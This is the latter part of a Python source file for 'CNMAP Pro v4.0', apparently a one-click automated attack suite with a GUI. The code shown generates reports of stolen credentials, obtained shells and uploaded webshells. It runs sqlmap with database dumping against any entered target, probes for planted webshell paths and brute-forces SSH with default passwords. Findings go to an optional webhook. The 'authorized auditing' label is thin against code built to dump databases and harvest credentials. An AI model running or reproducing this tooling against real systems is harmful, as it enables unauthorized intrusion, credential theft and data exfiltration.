        print(f"{self.GREEN}[+] HTML report saved: {html_file}{self.END}")
        
        # Markdown report
        md_file = self.results_dir / f"full_report_{timestamp}.md"
        self._generate_markdown_report(report, md_file)
        print(f"{self.GREEN}[+] Markdown report saved: {md_file}{self.END}")
        
        # Print summary to console
        self._print_summary(report)
        
        # Send webhook notification
        self._send_webhook({
            'type': 'scan_complete',
            'target': self.target,
            'summary': report['summary']
        })
        
        return report
    
    def _generate_html_report(self, report, filename):
        """Generate HTML report"""
        html = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>CNMAP Pro v4.0 - Security Audit Report</title>
            <style>
                body {{ font-family: 'Consolas', monospace; background: #0a0a0a; color: #00ff41; padding: 20px; }}
                .container {{ max-width: 1200px; margin: 0 auto; }}
                .header {{ background: #1a1a1a; padding: 20px; border: 2px solid #ff00ff; margin-bottom: 20px; }}
                h1 {{ color: #ff00ff; }}
                .section {{ background: #1a1a1a; padding: 15px; margin: 10px 0; border: 1px solid #333; }}
                .critical {{ color: #ff0044; }}
                .high {{ color: #ff6600; }}
                .medium {{ color: #ffaa00; }}
                .low {{ color: #00ff41; }}
                .info {{ color: #00ffff; }}
                table {{ width: 100%; border-collapse: collapse; }}
                td, th {{ padding: 8px; border: 1px solid #333; text-align: left; }}
                th {{ background: #2a2a2a; }}
                .vuln-item {{ margin: 5px 0; padding: 5px; background: #0a0a0a; border-left: 3px solid #ff00ff; }}
                .timestamp {{ color: #666; font-size: 12px; }}
            </style>
        </head>
        <body>
            <div class="container">
                <div class="header">
                    <h1>CNMAP Pro v4.0 - Security Audit Report</h1>
                    <p>Target: {report['target']} ({report['target_ip']})</p>
                    <p>Scan Time: {report['scan_time']}</p>
                    <p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
                </div>
                
                <div class="section">
                    <h2>Summary</h2>
                    <table>
                        <tr><td>Total Vulnerabilities:</td><td>{report['summary']['total_vulns']}</td></tr>
                        <tr><td>Critical:</td><td class="critical">{report['summary']['critical_vulns']}</td></tr>
                        <tr><td>High:</td><td class="high">{report['summary']['high_vulns']}</td></tr>
                        <tr><td>Medium:</td><td class="medium">{report['summary']['medium_vulns']}</td></tr>
                        <tr><td>Low:</td><td class="low">{report['summary']['low_vulns']}</td></tr>
                        <tr><td>Credentials Found:</td><td>{report['summary']['credentials_found']}</td></tr>
                        <tr><td>Shells Obtained:</td><td>{report['summary']['shells_obtained']}</td></tr>
                        <tr><td>Webshells Uploaded:</td><td>{report['summary']['webshells_uploaded']}</td></tr>
                    </table>
                </div>
                
                <div class="section">
                    <h2>Open Ports</h2>
                    <p>{', '.join(report['ports_found']) if report['ports_found'] else 'None'}</p>
                </div>
                
                <div class="section">
                    <h2>Vulnerabilities</h2>
                    {self._generate_html_vulns(report['vulnerabilities'])}
                </div>
                
                <div class="section">
                    <h2>Credentials Found</h2>
                    <ul>
                        {''.join([f'<li>{cred}</li>' for cred in report['credentials']]) if report['credentials'] else '<li>None</li>'}
                    </ul>
                </div>
                
                <div class="section">
                    <h2>Shells Obtained</h2>
                    <ul>
                        {''.join([f'<li class="critical">{shell}</li>' for shell in report['shells']]) if report['shells'] else '<li>None</li>'}
                    </ul>
                </div>
                
                <div class="section">
                    <h2>Webshells</h2>
                    <ul>
                        {''.join([f'<li class="info">{ws}</li>' for ws in report['webshells']]) if report['webshells'] else '<li>None</li>'}
                    </ul>
                </div>
                
                <div class="section">
                    <h2>Sensitive Files Found</h2>
                    <ul>
                        {''.join([f'<li>{sf["value"]} ({sf["type"]})</li>' for sf in report['sensitive_files'][:20]]) if report['sensitive_files'] else '<li>None</li>'}
                    </ul>
                </div>
            </div>
        </body>
        </html>
        """
        
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(html)
    
    def _generate_html_vulns(self, vulns):
        """Generate HTML for vulnerabilities"""
        if not vulns:
            return '<p>No vulnerabilities found.</p>'
        
        html = '<table><tr><th>Type</th><th>Severity</th><th>Details</th></tr>'
        for vuln in vulns:
            severity = vuln.get('severity', 'Unknown')
            severity_class = severity.lower()
            details = vuln.get('url', '') or vuln.get('description', '')
            html += f'<tr><td>{vuln.get("type", "Unknown")}</td><td class="{severity_class}">{severity}</td><td>{details}</td></tr>'
        html += '</table>'
        return html
    
    def _generate_markdown_report(self, report, filename):
        """Generate Markdown report"""
        md = f"""# CNMAP Pro v4.0 - Security Audit Report

## Target Information
- **Target:** {report['target']}
- **IP Address:** {report['target_ip']}
- **Scan Time:** {report['scan_time']}
- **Generated:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

## Summary
| Metric | Value |
|--------|-------|
| Total Vulnerabilities | {report['summary']['total_vulns']} |
| Critical | {report['summary']['critical_vulns']} |
| High | {report['summary']['high_vulns']} |
| Medium | {report['summary']['medium_vulns']} |
| Low | {report['summary']['low_vulns']} |
| Credentials Found | {report['summary']['credentials_found']} |
| Shells Obtained | {report['summary']['shells_obtained']} |
| Webshells Uploaded | {report['summary']['webshells_uploaded']} |

## Open Ports
{', '.join(report['ports_found']) if report['ports_found'] else 'None'}

## Vulnerabilities
"""
        for vuln in report.get('vulnerabilities', []):
            md += f"""
### {vuln.get('type', 'Unknown')}
- **Severity:** {vuln.get('severity', 'Unknown')}
- **Details:** {vuln.get('url', vuln.get('description', 'N/A'))}
- **Timestamp:** {vuln.get('timestamp', 'N/A')}
"""
        
        md += """
## Credentials Found
"""
        for cred in report.get('credentials', []):
            md += f"- {cred}\n"
        
        md += """
## Shells Obtained
"""
        for shell in report.get('shells', []):
            md += f"- {shell}\n"
        
        md += """
## Webshells
"""
        for ws in report.get('webshells', []):
            md += f"- {ws}\n"
        
        md += """
## Sensitive Files Found
"""
        for sf in report.get('sensitive_files', []):
            md += f"- {sf['value']} ({sf['type']})\n"
        
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(md)
    
    def _print_summary(self, report):
        """Print summary to console"""
        print(f"\n{self.BOLD}{self.YELLOW}[+] EXPLOITATION SUMMARY{self.END}")
        print(f"{self.CYAN}{'-'*40}{self.END}")
        print(f"{self.GREEN}Target: {report['target']}{self.END}")
        print(f"{self.GREEN}IP: {report['target_ip']}{self.END}")
        print(f"{self.GREEN}Open Ports: {len(report['ports_found'])}{self.END}")
        print(f"{self.RED}Vulnerabilities: {report['summary']['total_vulns']}{self.END}")
        print(f"{self.RED}Critical: {report['summary']['critical_vulns']}{self.END}")
        print(f"{self.YELLOW}Credentials: {report['summary']['credentials_found']}{self.END}")
        print(f"{self.PURPLE}Sensitive Data: {report['summary']['sensitive_data_points']}{self.END}")
        print(f"{self.GREEN}Shells: {report['summary']['shells_obtained']}{self.END}")
        print(f"{self.CYAN}Webshells: {report['summary']['webshells_uploaded']}{self.END}")
        
        # Show credentials
        if report['credentials']:
            print(f"\n{self.BOLD}{self.GREEN}[?] CREDENTIALS FOUND:{self.END}")
            for cred in report['credentials']:
                print(f"  {self.YELLOW}{cred}{self.END}")
        
        # Show shells
        if report['shells']:
            print(f"\n{self.BOLD}{self.RED}[?] SHELLS OBTAINED:{self.END}")
            for shell in report['shells']:
                print(f"  {self.RED}{shell}{self.END}")
        
        # Show webshells
        if report['webshells']:
            print(f"\n{self.BOLD}{self.PURPLE}[?] WEBSHELLS:{self.END}")
            for shell in report['webshells']:
                print(f"  {self.CYAN}{shell}{self.END}")
        
        # Show sensitive data
        if report['sensitive_files']:
            print(f"\n{self.BOLD}{self.PURPLE}[?] SENSITIVE DATA FOUND:{self.END}")
            for sf in report['sensitive_files'][:10]:  # Show top 10
                print(f"  {self.CYAN}{sf['type']}: {sf['value']}{self.END}")
            if len(report['sensitive_files']) > 10:
                print(f"  {self.YELLOW}... and {len(report['sensitive_files']) - 10} more{self.END}")
        
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.GREEN}[?] AUTOMATIC EXPLOITATION COMPLETE!{self.END}")
        print(f"{self.YELLOW}[?] All findings saved to: {self.results_dir}{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
    
    # ================================================================
    # [+] MAIN METHOD
    # ================================================================
    
    def auto_attack(self, target):
        """Main method - does EVERYTHING automatically"""
        print(f"\n{self.RED}{self.BOLD}{'='*60}{self.END}")
        print(f"{self.RED}{self.BOLD}[?] CNMAP PRO v4.0 - FULL AUTO SUITE [?]{self.END}")
        print(f"{self.RED}{self.BOLD}{'='*60}{self.END}")
        print(f"{self.YELLOW}Target: {target}{self.END}")
        print(f"{self.YELLOW}Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{self.END}")
        print(f"{self.YELLOW}Results: {self.results_dir}{self.END}")
        print(f"{self.RED}{'='*60}{self.END}")
        
        # Phase 1: Recon
        self.phase1_recon(target)
        
        # Phase 2: Vulnerability Scan
        self.phase2_vuln_scan()
        
        # Phase 3: Exploitation
        self.phase3_exploit()
        
        # Phase 4: Report
        report = self.phase4_report()
        
        return report


# ===================================================================
# [+] GUI SUITE WITH REAL-TIME MONITORING
# ===================================================================

class CNMAPProGUI:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("CNMAP Pro v4.0 - Full Auto Suite")
        self.root.geometry("1400x900")
        self.root.configure(bg='#0a0a0a')
        
        self.engine = None
        self.running = False
        
        self._build_gui()
        self._setup_shortcuts()
        
    def _build_gui(self):
        # Header
        header = tk.Frame(self.root, bg='#1a1a1a', pady=10)
        header.pack(fill='x')
        
        title = tk.Label(header, text="CNMAP Pro v4.0 - Full Auto Suite",
                        font=('Consolas', 24, 'bold'), bg='#1a1a1a', fg='#ff00ff')
        title.pack()
        
        subtitle = tk.Label(header, text="| Auto Reconnaissance ? Vuln Scan ? Exploitation ? Report |",
                           font=('Consolas', 12), bg='#1a1a1a', fg='#00ff41')
        subtitle.pack()
        
        # Main Frame
        main = tk.Frame(self.root, bg='#0a0a0a', padx=10, pady=10)
        main.pack(fill='both', expand=True)
        
        # Left Panel - Controls
        left = tk.Frame(main, bg='#1a1a1a', padx=15, pady=15, bd=2, relief='solid', highlightbackground='#ff00ff')
        left.pack(side='left', fill='y', padx=(0, 10))
        left.pack_propagate(False)
        left.config(width=400)
        
        # Target Input
        tk.Label(left, text="[?] TARGET (IP or URL):", font=('Consolas', 12, 'bold'),
                bg='#1a1a1a', fg='#00ffff').pack(anchor='w', pady=(0, 5))
        
        self.target_var = tk.StringVar()
        self.entry_target = tk.Entry(left, textvariable=self.target_var,
                                    font=('Consolas', 14), bg='#000000', fg='#00ff41',
                                    insertbackground='#00ff41', bd=2, relief='solid')
        self.entry_target.pack(fill='x', pady=(0, 10))
        self.entry_target.insert(0, "127.0.0.1")
        
        # Webhook URL
        tk.Label(left, text="[?] WEBHOOK URL (optional):", font=('Consolas', 12, 'bold'),
                bg='#1a1a1a', fg='#00ffff').pack(anchor='w', pady=(5, 0))
        
        self.webhook_var = tk.StringVar()
        self.entry_webhook = tk.Entry(left, textvariable=self.webhook_var,
                                     font=('Consolas', 12), bg='#000000', fg='#00ff41',
                                     insertbackground='#00ff41', bd=2, relief='solid')
        self.entry_webhook.pack(fill='x', pady=(0, 10))
        self.entry_webhook.insert(0, "")
        
        # Info Labels
        info_frame = tk.Frame(left, bg='#1a1a1a')
        info_frame.pack(fill='x', pady=10)
        
        self.lbl_status = tk.Label(info_frame, text="[+] Status: Ready",
                                  font=('Consolas', 11), bg='#1a1a1a', fg='#00ff41')
        self.lbl_status.pack(anchor='w')
        
        self.lbl_vulns = tk.Label(info_frame, text="[?] Vulnerabilities: 0",
                                 font=('Consolas', 11), bg='#1a1a1a', fg='#ffaa00')
        self.lbl_vulns.pack(anchor='w')
        
        self.lbl_creds = tk.Label(info_frame, text="[?] Credentials: 0",
                                 font=('Consolas', 11), bg='#1a1a1a', fg='#00ffff')
        self.lbl_creds.pack(anchor='w')
        
        self.lbl_shells = tk.Label(info_frame, text="[?] Shells: 0",
                                  font=('Consolas', 11), bg='#1a1a1a', fg='#ff0044')
        self.lbl_shells.pack(anchor='w')
        
        self.lbl_sensitive = tk.Label(info_frame, text="[?] Sensitive Data: 0",
                                     font=('Consolas', 11), bg='#1a1a1a', fg='#ff00ff')
        self.lbl_sensitive.pack(anchor='w')
        
        # Action Buttons
        btn_frame = tk.Frame(left, bg='#1a1a1a')
        btn_frame.pack(fill='x', pady=10)
        
        self.btn_start = tk.Button(btn_frame, text="[?] START FULL AUTO EXPLOITATION",
                                  font=('Consolas', 14, 'bold'), bg='#00ff41', fg='#000000',
                                  activebackground='#00cc33', activeforeground='#000000',
                                  bd=0, pady=15, cursor='hand2',
                                  command=self.start_attack)
        self.btn_start.pack(fill='x', pady=5)
        
        self.btn_stop = tk.Button(btn_frame, text="[?] STOP",
                                 font=('Consolas', 12, 'bold'), bg='#ff0044', fg='#ffffff',
                                 activebackground='#cc0033', activeforeground='#ffffff',
                                 bd=0, pady=10, cursor='hand2',
                                 state='disabled', command=self.stop_attack)
        self.btn_stop.pack(fill='x')
        
        # Quick Action Buttons
        quick_frame = tk.Frame(left, bg='#1a1a1a')
        quick_frame.pack(fill='x', pady=5)
        
        tk.Button(quick_frame, text="[?] SQLi Auto", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ffaa00', bd=1, relief='solid', pady=8,
                 command=self.quick_sqli).pack(fill='x', pady=2)
        
        tk.Button(quick_frame, text="[?] RCE Auto", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ff0044', bd=1, relief='solid', pady=8,
                 command=self.quick_rce).pack(fill='x', pady=2)
        
        tk.Button(quick_frame, text="[?] Creds Brute", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#00ffff', bd=1, relief='solid', pady=8,
                 command=self.quick_brute).pack(fill='x', pady=2)
        
        tk.Button(quick_frame, text="[?] Open Results", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ff00ff', bd=1, relief='solid', pady=8,
                 command=self.open_results).pack(fill='x', pady=2)
        
        # Right Panel - Output
        right = tk.Frame(main, bg='#0a0a0a')
        right.pack(side='right', fill='both', expand=True)
        
        # Output toolbar
        toolbar = tk.Frame(right, bg='#1a1a1a', pady=5)
        toolbar.pack(fill='x')
        
        tk.Label(toolbar, text="[?] LIVE OUTPUT LOG", font=('Consolas', 12, 'bold'),
                bg='#1a1a1a', fg='#00ffff').pack(side='left')
        
        tk.Button(toolbar, text="[?] Clear", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ffffff', bd=1, relief='solid', padx=10,
                 command=self.clear_output).pack(side='right', padx=2)
        
        tk.Button(toolbar, text="[?] Save", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#00ff41', bd=1, relief='solid', padx=10,
                 command=self.save_output).pack(side='right', padx=2)
        
        # Output text
        self.txt_output = scrolledtext.ScrolledText(right,
                                                   bg='#000000', fg='#00ff41',
                                                   font=('Consolas', 10),
                                                   insertbackground='#00ff41',
                                                   bd=2, relief='solid')
        self.txt_output.pack(fill='both', expand=True)
        
        # Text tags for colors
        self.txt_output.tag_config("RED", foreground='#ff0044')
        self.txt_output.tag_config("GREEN", foreground='#00ff41')
        self.txt_output.tag_config("YELLOW", foreground='#ffaa00')
        self.txt_output.tag_config("PURPLE", foreground='#ff00ff')
        self.txt_output.tag_config("CYAN", foreground='#00ffff')
        self.txt_output.tag_config("WHITE", foreground='#ffffff')
        self.txt_output.tag_config("BOLD", font=('Consolas', 10, 'bold'))
        
        # Status bar
        status_bar = tk.Frame(self.root, bg='#1a1a1a', pady=5)
        status_bar.pack(fill='x', side='bottom')
        
        self.lbl_time = tk.Label(status_bar, text=f"Time: {datetime.now().strftime('%H:%M:%S')}",
                                font=('Consolas', 10), bg='#1a1a1a', fg='#666')
        self.lbl_time.pack(side='left', padx=10)
        
        self.lbl_results_dir = tk.Label(status_bar, text="Results: Not started",
                                       font=('Consolas', 10), bg='#1a1a1a', fg='#666')
        self.lbl_results_dir.pack(side='right', padx=10)
        
        # Initial message
        self.print_output("\n" + "="*60 + "\n", "YELLOW")
        self.print_output("CNMAP Pro v4.0 - Full Auto Suite Loaded\n", "PURPLE")
        self.print_output("="*60 + "\n", "YELLOW")
        self.print_output("[+] Ready for authorized security auditing\n", "GREEN")
        self.print_output("[!] Enter target IP/URL and click START\n\n", "YELLOW")
        
        # Update time
        self._update_time()
    
    def _setup_shortcuts(self):
        """Setup keyboard shortcuts"""
        self.root.bind('<Control-c>', lambda e: self.stop_attack())
        self.root.bind('<Control-l>', lambda e: self.clear_output())
        self.root.bind('<Control-s>', lambda e: self.save_output())
        self.root.bind('<Return>', lambda e: self.start_attack())
    
    def _update_time(self):
        """Update time in status bar"""
        self.lbl_time.config(text=f"Time: {datetime.now().strftime('%H:%M:%S')}")
        self.root.after(1000, self._update_time)
    
    def print_output(self, text, tag=None):
        """Print to output with color"""
        self.txt_output.insert(tk.END, text, tag)
        self.txt_output.see(tk.END)
        self.root.update_idletasks()
    
    def clear_output(self):
        """Clear output"""
        self.txt_output.delete("1.0", tk.END)
        self.print_output("[?] Output cleared\n", "YELLOW")
    
    def save_output(self):
        """Save output to file"""
        content = self.txt_output.get("1.0", tk.END)
        if content.strip():
            filepath = filedialog.asksaveasfilename(defaultextension=".txt",
                                                  filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")])
            if filepath:
                with open(filepath, 'w', encoding='utf-8') as f:
                    f.write(content)
                messagebox.showinfo("Saved", f"Output saved to {filepath}")
    
    def open_results(self):
        """Open results directory"""
        if self.engine and hasattr(self.engine, 'results_dir'):
            import subprocess
            import platform
            results_dir = str(self.engine.results_dir)
            if platform.system() == 'Windows':
                os.startfile(results_dir)
            elif platform.system() == 'Darwin':
                subprocess.run(['open', results_dir])
            else:
                subprocess.run(['xdg-open', results_dir])
        else:
            messagebox.showinfo("Info", "No results directory yet. Run a scan first.")
    
    def start_attack(self):
        """Start automatic attack"""
        target = self.target_var.get().strip()
        if not target:
            messagebox.showerror("Error", "Please enter a target IP or URL")
            return
        
        webhook_url = self.webhook_var.get().strip() or None
        
        self.running = True
        self.btn_start.config(state='disabled', bg='#333333')
        self.btn_stop.config(state='normal')
        self.lbl_status.config(text="[+] Status: Auditing Target...", fg='#ffaa00')
        
        # Create engine
        self.engine = AutoExploitEngine(webhook_url=webhook_url)
        
        # Clear previous output
        self.clear_output()
        
        self.print_output(f"\n{'='*60}\n", "YELLOW")
        self.print_output(f"[?] TARGET: {target}\n", "PURPLE")
        self.print_output(f"[?] TIME: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n", "YELLOW")
        self.print_output(f"[?] RESULTS: {self.engine.results_dir}\n", "CYAN")
        self.print_output(f"{'='*60}\n\n", "YELLOW")
        
        self.lbl_results_dir.config(text=f"Results: {self.engine.results_dir}")
        
        # Run attack in separate thread
        threading.Thread(target=self._run_attack, args=(target,), daemon=True).start()
    
    def _run_attack(self, target):
        """Run attack in background thread"""
        try:
            # Redirect output to GUI
            old_stdout = sys.stdout
            sys.stdout = self
            
            report = self.engine.auto_attack(target)
            
            # Update GUI
            self.root.after(0, self._update_results, report)
            
            sys.stdout = old_stdout
            
        except Exception as e:
            self.print_output(f"\n[!] Error: {e}\n", "RED")
            import traceback
            self.print_output(traceback.format_exc(), "RED")
        finally:
            self.root.after(0, self._attack_complete)
    
    def write(self, text):
        """Redirect stdout to GUI"""
        # Remove ANSI codes
        text = re.sub(r'\033\[[0-9;]*m', '', text)
        
        # Determine color based on content
        if '[!]' in text or 'VULNERABLE' in text or 'found' in text or 'Critical' in text:
            self.root.after(0, self.print_output, text, "RED")
        elif '[+]' in text or 'success' in text.lower() or 'Complete' in text:
            self.root.after(0, self.print_output, text, "GREEN")
        elif '[!]' in text or 'warning' in text.lower():
            self.root.after(0, self.print_output, text, "YELLOW")
        elif '[*]' in text or 'phase' in text.lower() or 'Scanning' in text:
            self.root.after(0, self.print_output, text, "CYAN")
        elif '[?]' in text or 'CREDENTIALS' in text or 'SHELLS' in text:
            self.root.after(0, self.print_output, text, "PURPLE")
        else:
            self.root.after(0, self.print_output, text, "WHITE")
    
    def flush(self):
        """Required for stdout redirection"""
        pass
    
    def _update_results(self, report):
        """Update GUI with results"""
        vulns = report.get('summary', {}).get('total_vulns', 0)
        creds = report.get('summary', {}).get('credentials_found', 0)
        shells = report.get('summary', {}).get('shells_obtained', 0)
        sensitive = report.get('summary', {}).get('sensitive_data_points', 0)
        
        self.lbl_vulns.config(text=f"[?] Vulnerabilities: {vulns}")
        self.lbl_creds.config(text=f"[?] Credentials: {creds}")
        self.lbl_shells.config(text=f"[?] Shells: {shells}")
        self.lbl_sensitive.config(text=f"[?] Sensitive Data: {sensitive}")
        
        if shells > 0:
            self.lbl_status.config(text="[?] Status: SHELL OBTAINED!", fg='#ff0044')
        elif vulns > 0:
            self.lbl_status.config(text="[!] Status: Vulnerabilities Found", fg='#ffaa00')
        else:
            self.lbl_status.config(text="[?] Status: Scan Complete", fg='#00ff41')
    
    def _attack_complete(self):
        """Called when attack completes"""
        self.running = False
        self.btn_start.config(state='normal', bg='#00ff41')
        self.btn_stop.config(state='disabled')
        
        if "SHELL OBTAINED" not in self.lbl_status.cget('text'):
            self.lbl_status.config(text="[+] Status: Ready", fg='#00ff41')
        
        self.print_output("\n[?] Attack Complete!\n", "GREEN")
    
    def stop_attack(self):
        """Stop attack"""
        self.running = False
        self.btn_start.config(state='normal', bg='#00ff41')
        self.btn_stop.config(state='disabled')
        self.lbl_status.config(text="[?] Status: Stopped by User", fg='#ff0044')
        self.print_output("\n[?] Attack stopped by user\n", "RED")
    
    def quick_sqli(self):
        """Quick SQL injection"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting SQLi on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_sqli_thread, args=(target,), daemon=True).start()
    
    def _quick_sqli_thread(self, target):
        try:
            cmd = ['sqlmap', '-u', f'http://{target}', '--batch', '--level=3', '--risk=2', '--dump']
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
            self.root.after(0, self.print_output, f"SQLi Results:\n{result.stdout}\n", "GREEN")
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def quick_rce(self):
        """Quick RCE check"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting RCE check on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_rce_thread, args=(target,), daemon=True).start()
    
    def _quick_rce_thread(self, target):
        try:
            endpoints = ['/cgi-bin/', '/cmd.php', '/shell.php', '/exec.php', '/exec', '/cmd', '/system']
            for endpoint in endpoints:
                url = f"http://{target}{endpoint}"
                try:
                    response = requests.get(url, timeout=3)
                    if response.status_code == 200:
                        self.root.after(0, self.print_output, f"[!] Possible RCE: {url}\n", "RED")
                except:
                    pass
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def quick_brute(self):
        """Quick credential brute force"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting credential brute force on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_brute_thread, args=(target,), daemon=True).start()
    
    def _quick_brute_thread(self, target):
        try:
            # Try SSH
            for user in ['admin', 'root', 'user', 'test', 'ubuntu']:
                for passwd in ['admin', 'password', '123456', 'root', 'toor', 'pass123']:
                    try:
                        ssh = paramiko.SSHClient()
                        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                        ssh.connect(target, username=user, password=passwd, timeout=2)
                        self.root.after(0, self.print_output, f"[?] SSH Creds: {user}:{passwd}\n", "GREEN")
                        ssh.close()
                        return
                    except:
                        pass
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def run(self):
        """Run GUI"""
        self.root.mainloop()


# ===================================================================
# [+] MAIN
# ===================================================================

def main():
    print("""
==================================================
CNMAP Pro v4.0 - "FULL AUTO SUITE" EDITION
-------------------------------------------------------------------
[?] 100% AUTOMATED - Just enter IP/URL and watch!
[+] Reconnaissance -> Vulnerability Scan -> Exploitation -> Report
[+] Auto-save all findings to: JSON, CSV, SQLite, TXT, HTML, MD
[+] Real-time webhook notifications
[+] All in ONE CLICK!
==================================================
    """)
    
    # Check requirements
    missing = []
    for tool in ['nmap', 'sqlmap']:
        if not shutil.which(tool):
            missing.append(tool)
    
    if missing:
        print(f"[!] Missing tools: {', '.join(missing)}")
        print("Install: sudo apt install " + " ".join(missing))
    
    try:
        # Try to start GUI
        app = CNMAPProGUI()
        app.run()
    except Exception as e:
        print(f"\n[!] GUI failed: {e}")
        print("Falling back to CLI mode...\n")
        
        # CLI mode
        target = input("Enter target IP/URL: ").strip()
        if target:
            webhook = input("Enter webhook URL (optional, press Enter to skip): ").strip() or None
            engine = AutoExploitEngine(webhook_url=webhook)
            engine.auto_attack(target)


if __name__ == "__main__":
    # Handle Ctrl+C gracefully
    signal.signal(signal.SIGINT, lambda sig, frame: sys.exit(0))
    main()